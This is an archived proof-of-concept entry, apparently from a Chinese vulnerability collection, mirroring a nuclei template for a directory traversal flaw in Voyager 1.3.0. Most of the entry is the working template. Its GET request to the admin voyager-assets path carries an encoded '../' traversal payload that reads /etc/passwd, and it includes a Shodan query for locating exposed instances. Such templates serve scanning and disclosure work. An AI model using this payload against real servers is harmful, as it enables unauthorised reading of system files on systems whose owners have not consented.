---
title: 'voyager-lfi: Voyager 1.3.0 - Directory Traversal'
cve: ''
severity: 高危
type: ''
vendor: voyager_project
product: Voyager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/voyager-lfi.yaml
biupoc_url: https://poc.biu.life/ti/sdf-S1zA7Y_QrSTbXveAJ_TTcHEW34NGyJoVWtTkeolUDNrGDZ1VMmjbN3oOtbg9AHAtDRlCCuw5YWVnBWzHRG1PUA
references:
- https://www.vulncheck.com/advisories/voyager-directory-traversal
- https://www.exploit-db.com/exploits/47875
- https://nvd.nist.gov/vuln/detail/CVE-2020-37214
- https://github.com/advisories/GHSA-w79v-5572-69vq
- https://www.sentinelone.com/vulnerability-database/cve-2020-37214/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/voyager-lfi.yaml
- https://s4e.io/tools/voyager-local-file-inclusion-lfi
- https://www.endorlabs.com/vulnerability/cve-2020-37214
---

# voyager-lfi: Voyager 1.3.0 - Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sdf-S1zA7Y_QrSTbXveAJ_TTcHEW34NGyJoVWtTkeolUDNrGDZ1VMmjbN3oOtbg9AHAtDRlCCuw5YWVnBWzHRG1PUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Voyager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Voyager 1.3.0 is vulnerable to local file inclusion.

## PoC

```yaml
id: voyager-lfi

info:
  name: Voyager 1.3.0 - Directory Traversal
  author: mammad_rahimzada
  severity: high
  description: |
    Voyager 1.3.0 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/47875
  classification:
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:voyager_project:voyager:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"voyager-assets"
    product: voyager
    vendor: voyager_project
  tags: voyager,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/voyager-assets?path=.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2F.....%2F%2F%2Fetc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f66fdd87458f04e80ae9c852fecdf298fc32b6dafd96171c757e55ce93f29aba022100f7a3a9f5abf6c448aa1dd614bc760cd72fca9c1a8e8b7e1030a9c483259890d7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_voyager-lfi-voyager-1-3-0-directory-traversal.yaml`](../../pocs/2025/2025_voyager-lfi-voyager-1-3-0-directory-traversal.yaml)


## 参考链接

- https://www.vulncheck.com/advisories/voyager-directory-traversal
- https://www.exploit-db.com/exploits/47875
- https://nvd.nist.gov/vuln/detail/CVE-2020-37214
- https://github.com/advisories/GHSA-w79v-5572-69vq
- https://www.sentinelone.com/vulnerability-database/cve-2020-37214/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/voyager-lfi.yaml
- https://s4e.io/tools/voyager-local-file-inclusion-lfi
- https://www.endorlabs.com/vulnerability/cve-2020-37214
